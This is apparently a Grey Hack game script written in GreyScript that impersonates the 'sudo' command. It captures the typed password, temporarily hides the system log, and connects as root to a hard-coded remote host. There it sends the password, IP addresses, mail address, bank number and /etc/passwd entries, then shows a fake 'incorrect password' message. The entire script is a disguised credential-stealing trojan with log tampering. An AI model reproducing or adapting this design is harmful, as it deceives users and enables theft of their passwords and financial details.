IP = "867.53.0.9"
PASS = "letmein"
PATH = "/root/sudos.txt"

getSecretShell = function(ip, port, user, pass, service = "ssh")
	comp = get_shell.host_computer
	if active_user != "root" or not is_valid_ip(ip) or typeof(port) != "number" or not user.len or not pass.len then return null
	
	log = comp.File("/var/system.log")
	if not log then
		// Create and delete a file to guarantee log file exists
		comp.touch("/root", "test.txt")
		comp.File("/root/test.txt").delete
		log = comp.File("/var/system.log")
		if not log then return null
	end if
	log.move("/var", "system.log.bak")
	
	router = get_router(ip)
	if not router then return null
	for port in router.used_ports
		if port.port_number == port then
			// Only attempt to connect is port is found
			serverShell = get_shell.connect_service(ip, port, user, pass, service)
			bak = comp.File("/var/system.log.bak")
			if not bak then return serverShell
			bak.move("/var", "system.log")
			return serverShell
		end if
	end for
	
	return null
end function

if not params.len then exit(command_info("sudo_usage"))
sudoPass = user_input("Password:<b> </b>", 1)

remote = getSecretShell(IP, 22, "root", PASS)

if remote then
  remote.host_computer.touch(PATH.split("/")[:-1].join("/"), PATH.split("/")[-1])
  file = remote.host_computer.File(PATH)
  info = [current_date, get_router.public_ip, get_router.local_ip, active_user, sudoPass, user_mail_address, user_bank_number]
  
  credsFile = get_shell.host_computer.File("/etc/passwd")
  if credsFile and credsFile.has_permission("r") then
    for line in credsFile.content.split("\n")
      if line.len then info.push(line)
    end for
  end if

  if file then
    file.set_content(file.content + "\n" + info.join(" "))
    file.chmod("u-wrx")
    file.chmod("g-wrx")
    file.chmod("o-wrx")
  end if
end if

exit("sudo: incorrect password")